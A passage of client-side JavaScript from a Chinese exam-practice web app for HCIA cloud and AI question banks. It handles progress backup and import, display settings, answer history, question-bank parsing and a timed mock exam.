    if (e.key === "/" && !typing) { e.preventDefault(); openSearch(); }
  });

  on("expProg", "click", function () {
    var blob = new Blob([JSON.stringify({ v: 2, at: new Date().toISOString(), data: store }, null, 2)], { type: "application/json" });
    var a = document.createElement("a");
    a.href = URL.createObjectURL(blob);
    a.download = "tiku-progress-" + new Date().toISOString().slice(0, 10) + ".json";
    a.click();
    setTimeout(function () { URL.revokeObjectURL(a.href); }, 2000);
  });
  on("impProg", "click", function () { document.getElementById("progFile").click(); });
  on("progFile", "change", function () {
    var f = document.getElementById("progFile").files[0];
    if (!f) return;
    var fr = new FileReader();
    fr.onload = function () {
      var d = null;
      try {
        var j = JSON.parse(String(fr.result || "{}"));
        d = j.data || j;
      } catch (e) { d = null; }
      if (!d || typeof d !== "object" || !d.ans) { msg("这份文件不是进度备份"); return; }
      if (!window.confirm("用这份进度覆盖本机记录？自建题库也会一并替换。")) { return; }
      store.ans = d.ans || {};
      store.wrong = d.wrong || [];
      store.mark = d.mark || [];
      store.cache = d.cache || {};
      store.custom = d.custom || [];
      store.wrongAt = d.wrongAt || {};
      store.sched = d.sched || {};
      persist();
      renderBanks();
      msg("已导入进度：已答 " + Object.keys(store.ans).length + " 题，自建题库 " + store.custom.length + " 套");
    };
    fr.readAsText(f, "utf-8");
  });

  on("reviewAll", "click", function () { openReview(allItems(), "全部题库"); });
  on("reportAll", "click", function () { openReport(allItems(), "全部题库"); });
  on("paperAll", "click", function () { openPaper(allItems(), "全部题库", "card"); });
  on("setAll", "click", openSettings);
  on("setBtn", "click", openSettings);

  function openSettings() {
    renderSettings();
    openOverlay("setOv");
  }
  function renderSettings() {
    Array.prototype.forEach.call(document.querySelectorAll("[data-set-read]"), function (b) {
      b.classList.toggle("on", b.getAttribute("data-set-read") === SET.read);
    });
    Array.prototype.forEach.call(document.querySelectorAll("[data-set-size]"), function (b) {
      b.classList.toggle("on", b.getAttribute("data-set-size") === SET.size);
    });
    Array.prototype.forEach.call(document.querySelectorAll("[data-set-density]"), function (b) {
      b.classList.toggle("on", b.getAttribute("data-set-density") === SET.density);
    });
    Array.prototype.forEach.call(document.querySelectorAll("[data-set-accent]"), function (b) {
      b.classList.toggle("on", b.getAttribute("data-set-accent") === SET.accent);
    });
    Array.prototype.forEach.call(document.querySelectorAll("[data-set-el]"), function (b) {
      b.classList.toggle("on", SET[b.getAttribute("data-set-el")] === b.getAttribute("data-val"));
    });
    var color = document.getElementById("setColor");
    if (color) color.value = SET.custom;
    var dot = document.getElementById("setColorDot");
    if (dot) dot.style.background = SET.custom;
    var tags = document.getElementById("setTags");
    if (tags) tags.checked = SET.tags;
    Array.prototype.forEach.call(document.querySelectorAll("[data-set-next]"), function (b) {
      b.classList.toggle("on", String(SET.autoNext) === b.getAttribute("data-set-next"));
    });
    var quick = document.getElementById("setQuick");
    if (quick) quick.checked = !!SET.quickPick;
    Array.prototype.forEach.call(document.querySelectorAll("[data-set-ansmode]"), function (b) {
      b.classList.toggle("on", SET.ansMode === b.getAttribute("data-set-ansmode"));
    });
    var lean = document.getElementById("setLean");
    if (lean) lean.checked = !!SET.lean;
    var osh = document.getElementById("setOptShuffle");
    if (osh) osh.checked = !!SET.optShuffle;
  }
  function refreshReading() {
    if (!document.getElementById("stage").hidden && S.items.length) {
      if ((S.bank || "").indexOf("case:") === 0) renderBankBar(S.bank.slice(5));
      renderQ();
    }
    if (!document.getElementById("paperOv").hidden) renderPaper();
  }
  document.getElementById("setOv").addEventListener("click", function (e) {
    var b = e.target.closest ? e.target.closest("[data-set-read],[data-set-size],[data-set-density],[data-set-accent],[data-set-el],[data-set-next],[data-set-ansmode]") : null;
    if (!b) return;
    if (b.hasAttribute("data-set-ansmode")) {
      SET.ansMode = b.getAttribute("data-set-ansmode");
      applyAnsMode();
    }
    if (b.hasAttribute("data-set-next")) SET.autoNext = b.getAttribute("data-set-next");
    if (b.hasAttribute("data-set-read")) SET.read = b.getAttribute("data-set-read");
    if (b.hasAttribute("data-set-size")) SET.size = b.getAttribute("data-set-size");
    if (b.hasAttribute("data-set-density")) SET.density = b.getAttribute("data-set-density");
    if (b.hasAttribute("data-set-accent")) SET.accent = b.getAttribute("data-set-accent");
    if (b.hasAttribute("data-set-el")) SET[b.getAttribute("data-set-el")] = b.getAttribute("data-val");
    saveSet();
    renderSettings();
    renderAutoNextBtn();
    refreshReading();
  });
  on("setColor", "input", function () {
    SET.accent = "custom";
    SET.custom = document.getElementById("setColor").value;
    saveSet();
    renderSettings();
    refreshReading();
  });
  on("setTags", "change", function () {
    SET.tags = document.getElementById("setTags").checked;
    saveSet();
  });
  on("setQuick", "change", function () {
    SET.quickPick = document.getElementById("setQuick").checked;
    saveSet();
    flashNav(SET.quickPick ? "单选 / 判断 点选即判已开" : "单选 / 判断 点选即判已关，改回选完点「提交答案」");
  });
  on("setLean", "change", function () {
    SET.lean = document.getElementById("setLean").checked;
    S.metaOpen = false;
    saveSet();
    S.metaOpen = !SET.lean;
    refreshReading();
    flashNav(SET.lean ? "简洁界面已开：标签收进「⋯」" : "简洁界面已关：标签全部展开");
  });
  on("setOptShuffle", "change", function () {
    SET.optShuffle = document.getElementById("setOptShuffle").checked;
    S.optPerm = {};
    saveSet();
    refreshReading();
    flashNav(SET.optShuffle ? "选项乱序已开：选项位置每次进来重排，字母仍是原卷字母" : "选项乱序已关：选项回到原卷顺序");
  });
  on("setReset", "click", function () {
    SET.read = "lean"; SET.size = "m"; SET.density = "md"; SET.accent = "green"; SET.tags = true;
    SET.q = "plain"; SET.right = "full"; SET.ans = "solid"; SET.exp = "normal"; SET.custom = "#0E5A46";
    SET.autoNext = "1.5"; SET.quickPick = true;
    SET.ansMode = "doc"; SET.lean = true; SET.optShuffle = false;
    applyAnsMode();
    saveSet();
    renderSettings();
    renderAutoNextBtn();
    refreshReading();
  });
  on("paperBtn", "click", function () { openPaper(paperScope(), paperTitle(), "card"); });
  on("memBtn", "click", function () {
    if (!S.items.length) { flashNav("先进入一套题库"); return; }
    openMem(S.items, S.i, document.getElementById("stageBank").textContent);
  });
  /* 做过的场次：单条删、撤回、按题清记录 */
  on("histBtn", "click", function () { renderHist(); openOverlay("histOv"); });
  document.getElementById("histOv").addEventListener("click", function (e) {
    var b = e.target.closest ? e.target.closest("[data-hdel]") : null;
    if (!b) return;
    var id = b.getAttribute("data-hdel"), idx = -1;
    for (var i = 0; i < store.hist.length; i++) { if (store.hist[i].id === id) idx = i; }
    if (idx < 0) return;
    store.histUndo = store.hist.splice(idx, 1)[0];
    persist();
    renderHist(); renderMyRec();
    flashNav("删掉 1 场，点「撤回刚才删掉的一条」可以找回");
  });
  on("histUndo", "click", function () {
    if (!store.histUndo) return;
    store.hist.unshift(store.histUndo);
    store.histUndo = null;
    persist(); renderHist(); renderMyRec();
    flashNav("已撤回，那场记录回来了");
  });
  on("histClear", "click", function () {
    store.hist = []; store.histUndo = null;
    persist(); renderHist(); renderMyRec();
    flashNav("场次记录已清空；答题、错题、排期都没动");
  });
  on("histQdel", "click", function () {
    var el = document.getElementById("histQid");
    var v = el ? parseInt(String(el.value).trim(), 10) : NaN;
    if (!v) { flashNav("先填题号：题干右下角 # 后面那串数字"); return; }
    var n = 0;
    ["ans", "sched", "wrongAt", "cache"].forEach(function (k) {
      if (store[k] && store[k][v] !== undefined) { delete store[k][v]; n++; }
    });
    var w0 = store.wrong.length, m0 = store.mark.length;
    store.wrong = store.wrong.filter(function (x) { return x !== v; });
    store.mark = store.mark.filter(function (x) { return x !== v; });
    n += (w0 - store.wrong.length) + (m0 - store.mark.length);
    persist();
    if (el) el.value = "";
    if (S.items.length) { renderQ(); renderSheet(); renderProgress(); }
    flashNav(n ? "已清掉 #" + v + " 的记录（" + n + " 处）" : "#" + v + " 本来就没有记录");
  });
  Array.prototype.forEach.call(document.querySelectorAll("#paperOv [data-pptab]"), function (b) {
    b.addEventListener("click", function () { PP.mode = b.getAttribute("data-pptab"); PP.undoOnly = false; PP.ri = 0; renderPaper(); });
  });
  on("ppStart", "click", function () {
    if (!PP.items.length) return;
    closeOverlay("paperOv");
    openDrill("all", "seq", PP.items, PP.title);
  });
  on("ppUndo", "click", function () { PP.undoOnly = !PP.undoOnly; PP.filter = PP.undoOnly ? "undo" : "all"; renderPaper(); });
  on("ppWrong", "click", paperDrillWrong);
  on("toolsBtn", "click", function () { openOverlay("toolsOv"); });
  document.getElementById("toolsOv").addEventListener("click", function (e) {
    var b = e.target.closest ? e.target.closest("[data-tool]") : null;
    if (!b) return;
    var tool = b.getAttribute("data-tool");
    closeOverlay("toolsOv");
    var title = document.getElementById("stageBank").textContent || "当前题库";
    if (tool === "paper") openPaper(paperScope(), paperTitle(), "card");
    else if (tool === "settings") openSettings();
    else if (tool === "seg") { if (!S.bank) S.bank = "hcia"; openSeg(); }
    else if (tool === "mem") { if (!S.items.length) { flashNav("先进入一套题库"); return; } openMem(S.items, S.i, title); }
    else if (tool === "tts") openTts(S.items.length ? "cur" : "all");
    else if (tool === "recite") {
      if (!S.items.length) { flashNav("先进入一套题库"); return; }
      S.recite = true;
      document.getElementById("reciteBtn").textContent = "退出速记模式";
      renderQ();
    }
    else if (tool === "review") openReview(S.items.length ? S.items : allItems(), title);
    else if (tool === "report") openReport(S.items.length ? S.items : allItems(), title);
    else if (tool === "hist") { renderHist(); openOverlay("histOv"); }
    else if (tool === "search") {
      var sc0 = "all";
      if (S.bank.indexOf("case:") === 0) {
        sc0 = (S.sub && S.sub !== "all") ? ("bank:" + S.sub) : ("case:" + S.bank.slice(5));
      } else if (S.bank && S.bank !== "all") {
        sc0 = "bank:" + S.bank;
      }
      openSearch(sc0);
    }
    else if (tool === "lnk") {
      if (!S.sub || S.sub === "all") { flashNav("先在这一例里点一个库，再复制它的网址"); return; }
      var lu = "https://medianigray.github.io/lingdu/b/" + S.sub + "/";
      var lok = function () { flashNav("已复制本库网址：" + lu); };
      if (navigator.clipboard && navigator.clipboard.writeText) {
        navigator.clipboard.writeText(lu).then(lok, function () { flashNav(lu); });
      } else flashNav(lu);
    }
    else if (tool === "export") document.getElementById("exportBtn").click();
    else if (tool === "reset") document.getElementById("resetBtn").click();
  });
  on("memPrev", "click", function () { memGo(-1); });
  on("ttsBtn", "click", function () { openTts(S.items.length ? "cur" : "all"); });
  /* 看板里切范围 / 直接开听 / 直接开做：都在统计面板内完成，不用先退出再进 */
  var cstatHost = document.getElementById("caseStatPanel");
  if (cstatHost) cstatHost.addEventListener("click", function (e) {
    var ck = (S.bank || "").indexOf("case:") === 0 ? S.bank.slice(5) : null;
    if (!ck) return;
    var lib = e.target.closest ? e.target.closest("[data-cstat-lib]") : null;
    if (lib) {
      var k = lib.getAttribute("data-cstat-lib");
      switchSub(k === "all" ? "all" : k);
      renderCaseStats(ck, S.sub);
      return;
    }
    var go = e.target.closest ? e.target.closest("[data-cstat-go]") : null;
    if (go) {
      var what = go.getAttribute("data-cstat-go");
      var its = buildCaseItems(ck, S.sub === "all" ? null : S.sub);
      if (what === "tts") { openTts(S.sub === "all" ? "case" : "set"); return; }
      if (!its.length) { flashNav("这个范围里没有题"); return; }
      if (what === "undo") {
        var un = its.filter(function (q) { return !store.ans[q.id]; });
        if (!un.length) { flashNav("这个范围已经做完了"); return; }
        openDrill(S.bank, "seq", un, CASES[ck].name + (S.sub === "all" ? "" : " · " + shortBankName(S.sub)) + " · 未做");
        return;
      }
      openDrill(S.bank, "seq", its, CASES[ck].name + (S.sub === "all" ? "" : " · " + shortBankName(S.sub)));
      return;
    }
    var qb = e.target.closest ? e.target.closest("[data-cstat-q]") : null;
    if (qb) {
      var no = qb.getAttribute("data-cstat-q");
      var hit = -1;
      (S.items || []).forEach(function (x, i) { if (String(x.no) === no) hit = i; });
      if (hit < 0) { flashNav("先切到这道题所在的套"); return; }
      switchCaseTab("drill");
      S.i = hit;
      renderAll();
    }
  });
  on("memNext", "click", function () { memGo(1); });
  on("memVeil", "click", function () { MEM.veil = !MEM.veil; renderMem(); });
  on("reviewBtn", "click", function () { openReview(S.items, document.getElementById("stageBank").textContent); });
  on("reportBtn", "click", function () { openReport(S.items, document.getElementById("stageBank").textContent); });
  Array.prototype.forEach.call(document.querySelectorAll(".overlay"), function (ov) {
    ov.addEventListener("click", function (e) { if (e.target === ov) closeOverlay(ov.id); });
  });
  Array.prototype.forEach.call(document.querySelectorAll("[data-close]"), function (b) {
    b.addEventListener("click", function () { closeOverlay(b.getAttribute("data-close")); });
  });
  on("rpCopy", "click", function () {
    var btn = document.getElementById("rpCopy");
    var done = function () { btn.textContent = "已复制"; setTimeout(function () { btn.textContent = "复制总结文本"; }, 1600); };
    if (navigator.clipboard && navigator.clipboard.writeText) {
      navigator.clipboard.writeText(RP_TEXT).then(done).catch(done);
    } else { done(); }
  });
  on("closeStage", "click", closeDrill);
  on("prevBtn", "click", function () { go(-1); });
  on("nextBtn", "click", function () { go(1); });
  /* 重做本组：把这一组题的「本轮作答」清掉，从头再来一遍；
     tries 不清，答题卡右上的小角标还记着这题做过几次、对过几次。 */
  on("retryBtn", "click", function () {
    var n = 0;
    (S.items || []).forEach(function (q) {
      if (store.ans[q.id]) n++;
      delete store.ans[q.id];
      delete store.sched[q.id];
      delete S.draft[q.id];
      var wi = store.wrong.indexOf(q.id);
      if (wi > -1) store.wrong.splice(wi, 1);
      if (store.wrongAt) delete store.wrongAt[q.id];
    });
    S.i = 0; S.ghosted = false; S.selfJudge = null;
    /* 随机档「重做本组」要连顺序一起换：不然清空答案后还是刚才那个次序，等于没重来 */
    if (S.mode === "rand") { S.salt = (S.salt || 1) + 1; S.optPerm = {}; S.items = typeScopeItems(); }
    persist(); renderQ(); renderSheet(); renderProgress(); renderPlan(); renderMyRec();
    flashNav(n ? ("本组已清空 " + n + " 题，从头再做；累计次数看答题卡角标") : "本组还没作答，直接开始");
  });
  /* 再乱一次：只重排先后，不动作答记录（记录挂在题目 id 上，跟着题走） */
  on("shufBtn", "click", function () {
    if (!S.items || !S.items.length) { flashNav("还没有题目可乱"); return; }
    var wasRand = S.mode === "rand";
    S.salt = (S.salt || 1) + 1; S.optPerm = {};
    S.items = typeScopeItems();
    /* 随机档是「全量洗牌」，其余档只换这一段已有题目的先后，筛选口径不变 */
    if (!wasRand) S.items = shuffleBy(S.items, "shuf:" + S.bank + ":" + S.sub + ":" + S.salt);
    S.i = 0; S.ghosted = false; S.selfJudge = null;
    renderAll();
    var qm = document.querySelector(".qmain"); if (qm) qm.scrollTop = 0;
    flashNav("已重排 " + S.items.length + " 题；作答记录按题跟着走，不丢" + (SET.optShuffle ? "；选项位置也一起重排" : ""));
  });
  on("submitBtn", "click", submit);
  on("ghostBtn", "click", function () {
    S.ghosted = !S.ghosted;
    document.getElementById("ghostBtn").textContent = S.ghosted ? "还原题干" : "遮题回忆";
    document.getElementById("stem").className = "stem" + (S.ghosted ? " ghost" : "");
    if (S.ghosted) setTimeout(function () {
      if (S.ghosted) {
        var s = document.getElementById("stem");
        if (s) s.classList.add("ghost");
      }
    }, 260);
  });
  on("markBtn", "click", function () {
    var q = S.items[S.i];
    if (!q) return;
    var i = store.mark.indexOf(q.id);
    if (i > -1) store.mark.splice(i, 1); else store.mark.push(q.id);
    persist(); renderQ(); renderSheet();
  });
  on("qaBtn", "click", function () {
    S.qa = !S.qa;
    document.getElementById("qaBtn").textContent = S.qa ? "回到答题卡" : "答案速查表";
    renderSheet();
  });
  on("reciteBtn", "click", function () {
    S.recite = !S.recite;
    document.getElementById("reciteBtn").textContent = S.recite ? "退出速记模式" : "速记扫读模式";
    renderQ();
  });
  on("resetBtn", "click", function () {
    if (!window.confirm("清空本机的做题记录、错题和标记？导入的自建题库保留。")) return;
    store.wrong = []; store.mark = []; store.ans = {}; store.cache = {}; store.wrongAt = {}; store.sched = {};
    store.hist = []; store.histUndo = null;
    S.draft = {};
    persist(); renderAll(); renderPlan();
  });
  on("exportBtn", "click", function () {
    var list = Q.filter(function (q) { return store.wrong.indexOf(q.id) > -1; });
    if (!list.length) { flashNav("还没有错题"); return; }
    var blob = new Blob([JSON.stringify(list, null, 2)], { type: "application/json" });
    var a = document.createElement("a");
    a.href = URL.createObjectURL(blob);
    a.download = "wrong-" + new Date().toISOString().slice(0, 10) + ".json";
    a.click();
    setTimeout(function () { URL.revokeObjectURL(a.href); }, 2000);
  });

  Array.prototype.forEach.call(document.querySelectorAll(".modes .chip"), function (c) {
    c.addEventListener("click", function () {
      var m = c.getAttribute("data-mode");
      /* 「分段刷题」不是模式档，自己走面板，别当成筛题条件 */
      if (!m) return;
      if (m === "all") {
        openDrill("all", "seq");
        S.mode = "all";
        markModes();
        return;
      }
      openDrill(S.bank, m);
      markModes();
      if (hdNarrow()) setHdMin(true, false);
    });
  });

  /* 自动判对错 + 分库切换 + 知识脑图 的绑定 */
  (function bindJudgeBankMind() {
    var an = document.getElementById("autoNextBtn");
    if (an) { an.addEventListener("click", cycleAutoNext); renderAutoNextBtn(); }

    var bar = document.getElementById("bankBar");
    if (bar) bar.addEventListener("click", function (ev) {
      var b = ev.target.closest ? ev.target.closest(".bkchip") : null;
      if (!b) return;
      switchSub(b.getAttribute("data-sub"));
      if (hdNarrow()) setHdMin(true, false);
    });

    /* 顶栏题型条：点哪种就只抽那种，成一整套连着做 */
    var tbar = document.getElementById("typeBar");
    if (tbar) tbar.addEventListener("click", function (ev) {
      var b = ev.target.closest ? ev.target.closest(".bkchip") : null;
      if (!b) return;
      applyType(b.getAttribute("data-qt"));
      if (hdNarrow()) setHdMin(true, false);
    });

    var mb = document.getElementById("mindBtn");
    if (mb) mb.addEventListener("click", openMind);
    var mback = document.getElementById("mindBack");
    if (mback) mback.addEventListener("click", closeMind);
    Array.prototype.forEach.call(document.querySelectorAll("#mindStage .chip[data-mdepth]"), function (c) {
      c.addEventListener("click", function () {
        MIND.depth = parseInt(c.getAttribute("data-mdepth"), 10) || 2;
        Array.prototype.forEach.call(document.querySelectorAll("#mindStage .chip[data-mdepth]"), function (x) {
          x.classList.toggle("on", x === c);
        });
        renderMind();
      });
    });
    var ms = document.getElementById("mindSvgBtn");
    if (ms) ms.addEventListener("click", mindExportSvg);
    var mp = document.getElementById("mindPngBtn");
    if (mp) mp.addEventListener("click", mindExportPng);
  })();

  function markTypes() {
    var cur = S.type || "all";    Array.prototype.forEach.call(document.querySelectorAll(".tfilters .chip"), function (x) {
      x.classList.toggle("on", x.getAttribute("data-qt") === cur);
    });
  }

  Array.prototype.forEach.call(document.querySelectorAll(".tfilters .chip"), function (c) {
    c.addEventListener("click", function () { applyType(c.getAttribute("data-qt")); });
  });

  Array.prototype.forEach.call(document.querySelectorAll(".side-filters .chip"), function (c) {
    c.addEventListener("click", function () {
      var f = c.getAttribute("data-filter");
      Array.prototype.forEach.call(document.querySelectorAll(".side-filters .chip"), function (x) { x.classList.remove("on"); });
      c.classList.add("on");
      for (var i = 0; i < S.items.length; i++) {
        var q = S.items[i], rec = store.ans[q.id];
        var hit = f === "all" ||
          (f === "undo" && !rec) ||
          (f === "wrong" && isWrongNow(q)) ||
          (f === "right" && isMastered(q)) ||
          (f === "mark" && store.mark.indexOf(q.id) > -1);
        if (hit) { S.i = i; S.ghosted = false; renderQ(); renderSheet(); renderProgress(); return; }
      }
      flashNav("没有符合筛选的题");
    });
  });

  document.addEventListener("keydown", function (e) {
    var tag = (e.target && e.target.tagName) || "";
    if (tag === "TEXTAREA" || tag === "INPUT") return;
    if (document.getElementById("stage").hidden) return;
    if (e.key === " ") { e.preventDefault(); document.getElementById("ghostBtn").click(); }
    if (e.key === "ArrowRight") { clearNextTimer(); go(1); }
    if (e.key === "ArrowLeft") { clearNextTimer(); go(-1); }
    if (e.key === "a" || e.key === "A") { e.preventDefault(); cycleAutoNext(); }
    if (e.key === "Escape") closeDrill();
    if (e.key === "Enter") {
      var cq = S.items[S.i];
      var shown = cq && !document.getElementById("fb").hidden && (store.ans[cq.id] || S.recite);
      if (shown) { clearNextTimer(); go(1); } else submit();
    }
  });

  /* 导入 */
  var dropZone = document.getElementById("dropZone"), fileInput = document.getElementById("fileInput");
  if (dropZone && fileInput) {
    dropZone.addEventListener("click", function () { fileInput.click(); });
    ["dragenter", "dragover"].forEach(function (ev) {
      dropZone.addEventListener(ev, function (e) { e.preventDefault(); dropZone.classList.add("hot"); });
    });
    ["dragleave", "drop"].forEach(function (ev) {
      dropZone.addEventListener(ev, function (e) { e.preventDefault(); dropZone.classList.remove("hot"); });
    });
    dropZone.addEventListener("drop", function (e) {
      var f = e.dataTransfer.files[0];
      if (f) readFile(f);
    });
    fileInput.addEventListener("change", function () {
      if (fileInput.files[0]) readFile(fileInput.files[0]);
    });
  }

  on("parseBtn", "click", function () {
    var text = document.getElementById("rawText").value;
    parsed = parseAny(text);
    if (!parsed.length) { msg("没解析出题目：检查是否带「1. 题干 / A. 选项 / 答案：X」结构"); renderPreview(); return; }
    var noAns = parsed.filter(function (q) { return !q.a.length; }).length;
    msg("解析出 " + parsed.length + " 题" + (noAns ? "，其中 " + noAns + " 题缺答案" : "，答案齐全"));
    renderPreview();
  });

  on("aiParseBtn", "click", function () {
    var api = lmApi();
    if (!api) { msg("本机没有可用语言模型，先用规则解析"); return; }
    var text = document.getElementById("rawText").value.trim();
    if (!text) { msg("先粘贴或拖入资料"); return; }
    msg("本机模型整理中…");
    var prompt = "把下面这份题库资料整理成 JSON 数组，每项形如 " +
      "{\"q\":\"题干\",\"o\":[\"选项A\",\"选项B\"],\"a\":\"A\",\"t\":\"s\"}。" +
      "题型 t 取值 s=单选、m=多选、j=判断；只输出 JSON 数组，不要解释。原始资料：\n" + text.slice(0, 3000);
    Promise.resolve(api.create ? api.create({ temperature: 0.1 }) : api.createSession()).then(function (sess) {
      return sess.prompt(prompt).then(function (out) {
        if (sess.destroy) { try { sess.destroy(); } catch (e) {} }
        return out;
      });
    }).then(function (out) {
      parsed = parseAny(String(out));
      if (!parsed.length) { msg("模型输出没能转成题目，换段资料再试"); return; }
      msg("本机模型整理出 " + parsed.length + " 题");
      renderPreview();
    }).catch(function () { msg("本机模型调用失败"); });
  });

  on("cloudQuickBtn", "click", quickOpen);
  on("quickClose", "click", quickCloseFn);
  on("qkSave", "click", quickSave);

  on("saveBankBtn", "click", function () {
    if (!parsed.length) return;
    var ts = Date.now();
    var key = "local-" + ts;
    var name = (parsedName || "本地导入") + " · " + new Date().toLocaleDateString("zh-CN");
    var qs = parsed.map(function (q, k) {
      var copy = {};
      Object.keys(q).forEach(function (k2) { copy[k2] = q[k2]; });
      copy.id = 800000 + (ts % 100000) * 100 + k;
      copy.b = key;
      copy.bn = name;
      return copy;
    });
    store.custom.push({ key: key, name: name, questions: qs });
    persist();
    renderBanks();
    msg("已存入本机：" + name + "（" + qs.length + " 题）");
    parsed = [];
    parsedName = "";
  });

  /* ---------- 第二例：考场实测 + 模拟考场 ---------- */
  var MOCK_KEY = "tikuHub.mock.v1";
  var MK = { items: [], i: 0, picks: {}, left: 0, timer: null, phase: "quiz", used: 0 };

  function examData() { return DATA.exam || null; }
  function mockPts(t) { return t === "m" ? 18 : 16; }
  function fmtClock(sec) {
    if (sec < 0) sec = 0;
    var m = Math.floor(sec / 60), s = sec % 60;
    return (m < 10 ? "0" : "") + m + ":" + (s < 10 ? "0" : "") + s;
  }
  function shuffleArr(a) {
    for (var i = a.length - 1; i > 0; i--) {
      var j = Math.floor(Math.random() * (i + 1));
      var t = a[i]; a[i] = a[j]; a[j] = t;
    }
    return a;
  }
  function mockHistory() {
    try { return JSON.parse(localStorage.getItem(MOCK_KEY) || "[]"); } catch (e) { return []; }
  }
  function mockHistorySave(rec) {
    var h = mockHistory();
    h.unshift(rec);
    try { localStorage.setItem(MOCK_KEY, JSON.stringify(h.slice(0, 5))); } catch (e) {}
  }

  function renderExamCard() {
    var el = document.getElementById("examCard");
    if (!el) return;
    var d = examData();
    if (!d || !d.records || !d.records.length) { el.hidden = true; return; }
    el.hidden = false;
    var best = d.records.slice().sort(function (a, b) { return (b.score || 0) - (a.score || 0); })[0];
    var chip = [], lab = { s: "单选", m: "多选", j: "判断" };
    if (best.byType) {
      ["s", "m", "j"].forEach(function (t) {
        var v = best.byType[t];
        if (v) chip.push('<em class="mk-chip">' + lab[t] + " " + v.right + "/" + v.n + " · " + v.score + "/" + v.full + " 分</em>");
      });
    }
    if (best.byDomain) {
      ["Cloud", "AI"].forEach(function (k) {
        var v = best.byDomain[k];
        if (v) chip.push('<em class="mk-chip">' + k + " " + v.right + "/" + v.n + " · " + v.score + "/" + v.full + " 分</em>");
      });
    }
    el.innerHTML = '<div><b>云赛道 · 考场实测（平台口径，不是题）</b>' +
      '<span>最高 <b class="mk-score">' + esc(String(best.score)) + "/" + esc(String(best.max)) + " 分</b> · " +
      (best.pass ? "已通过" : "未通过") + " · 客观题 " + esc(String(best.correct)) + "/" + esc(String(best.of)) +
      " 正确 · 用时 " + esc(String(best.used)) + "。" +
      "平台结果页只给题型汇总和技能图谱，不给逐题题干、选项与正确答案，须知也禁止抄录，所以这里只记口径，不录题原文。" +
      (chip.length ? "<br>" + chip.join("") : "") + "</span></div>" +
      '<button class="btn-line" data-mock="start">模拟考场</button>';
    bindMockEntry();
  }

  // 真题考场三场实测：压成一条，不再堆结论段落
  function examRunsHtml() {
    var d = DATA.examruns;
    if (!d || !d.records || !d.records.length) return "";
    var runs = d.records.map(function (r) {
      var ok = r.verdict === "通过";
      return '<em class="er-run' + (ok ? "" : " er-bad") + '">第' + esc(String(r.attempt)) + "场 " +
        esc(String(r.score)) + ' <i>· ' + esc(String(r.correct)) + "/" + esc(String(r.of)) + "</i></em>";
    }).join("");
    return '<div class="exam-runs"><span class="er-k">真题考场</span>' + runs +
      '<span class="er-note">次数 ' + esc(d.meta.limit.replace(/.*?(\d+\/\d+).*/, "$1")) +
      " 已用尽 · 判对 57 / 待核 3</span></div>";
  }

  function renderExamRuns(host) {
    if (!host) return;
    var h = examRunsHtml();
    if (!h) return;
    var old = host.querySelector(".exam-runs");
    if (old) old.remove();
    host.insertAdjacentHTML("beforeend", h);
  }

  function renderMockEntry() {
    var el = document.getElementById("mockEntry");
    if (!el) return;
    var d = examData();
    if (!d || !d.structure) { el.hidden = true; return; }
    el.hidden = false;
    var s = d.structure, hist = mockHistory(), last = hist[0];
    el.innerHTML = '<div><b>模拟考场 · ' + esc(String(s.types.s + s.types.m + s.types.j)) + " 题 / " +
      esc(String(s.total)) + " 分 / " + esc(String(s.minutes)) + " 分钟</b>" +
      '<span>按平台报告页的结构复刻：单选 ' + s.types.s + "（" + s.points.s + " 分）、多选 " + s.types.m + "（" + s.points.m +
      " 分）、判断 " + s.types.j + "（" + s.points.j + " 分），Cloud " + s.domain.Cloud + " + AI " + s.domain.AI +
      "。题源是本机题库（Cloud 取公开练习卷、AI 取 HCIA-AI 库），不是平台真题；Cloud 部分平台没给答案，交卷后你自己判对错。" +
      (last ? "<br>上次本站模拟：" + esc(String(last.score)) + "/" + esc(String(last.full)) + " · " + esc(String(last.at)) : "") +
      "</span></div>" +
      '<button class="btn-line" data-mock="start">开考</button>';
    bindMockEntry();
  }

  function bindMockEntry() {
    ["examCard", "mockEntry"].forEach(function (id) {
      var el = document.getElementById(id);
      if (!el || el.getAttribute("data-bound")) return;
      el.setAttribute("data-bound", "1");
      el.addEventListener("click", function (ev) {
        var b = ev.target.closest ? ev.target.closest("[data-mock]") : null;
        if (b && b.getAttribute("data-mock") === "start") { ev.stopPropagation(); mockOpen(); }
      });
    });
  }

  function mkBuild() {
    var pool = { cloud: { s: [], m: [], j: [] }, ai: { s: [], m: [], j: [] } };
    Q.forEach(function (q) {
      if (q.b === "cloudpub") { if (pool.cloud[q.t]) pool.cloud[q.t].push(q); }
      else if (q.b === "hcia") { if (pool.ai[q.t]) pool.ai[q.t].push(q); }
    });
    var want = { cloud: { s: 15, m: 16, j: 5 }, ai: { s: 10, m: 4, j: 10 } };
    var all = [];
    ["cloud", "ai"].forEach(function (side) {
      ["s", "m", "j"].forEach(function (t) {
        shuffleArr(pool[side][t].slice()).slice(0, want[side][t]).forEach(function (q) {
          all.push({ q: q, side: side, pts: mockPts(t), verdict: "unjudged" });
        });
      });
    });
    ["s", "m", "j"].forEach(function (t) {
      var target = { s: 25, m: 20, j: 15 }[t];
      var have = all.filter(function (it) { return it.q.t === t; }).length;
      if (have >= target) return;
      var spare = [];
      ["cloud", "ai"].forEach(function (side) {
        pool[side][t].forEach(function (q) {
          var used = all.some(function (it) { return it.q.id === q.id; });
          if (!used) spare.push({ q: q, side: side, pts: mockPts(t), verdict: "unjudged" });
        });
      });
      shuffleArr(spare).slice(0, target - have).forEach(function (it) { all.push(it); });
    });
    return shuffleArr(all);
  }

  function mockOpen() {
    var st = document.getElementById("mockStage");
    if (!st) return;
    /* 模考按题型抽全库的题：没取齐先去取 */
    if (!LQ.total) {
      bankWaiting("模考要抽全库的题");
      ensureBanks(["__all__"]).then(function () {
        bankWaited();
        mockOpen();
      }).catch(function (e) {
        bankWaited();
        flashNav("题库没取下来：" + ((e && e.message) || e));
      });
      return;
    }
    var d = examData() || {};
    var mins = (d.structure && d.structure.minutes) || 60;
    MK.items = mkBuild();
    MK.picks = {};
    MK.i = 0;
    MK.phase = "quiz";
    MK.left = mins * 60;
    MK.used = 0;
    st.hidden = false;
    document.body.style.overflow = "hidden";
    if (MK.timer) { clearInterval(MK.timer); MK.timer = null; }
    MK.timer = setInterval(function () {
      MK.left--;
      var cl = document.getElementById("mkClock");
      if (cl) cl.textContent = fmtClock(MK.left);
      if (MK.left <= 0 && MK.phase === "quiz") {
        clearInterval(MK.timer); MK.timer = null; mockSubmit(true);
      }
    }, 1000);
    renderMock();
  }

  function mockClose() {
    var st = document.getElementById("mockStage");
    if (st) st.hidden = true;
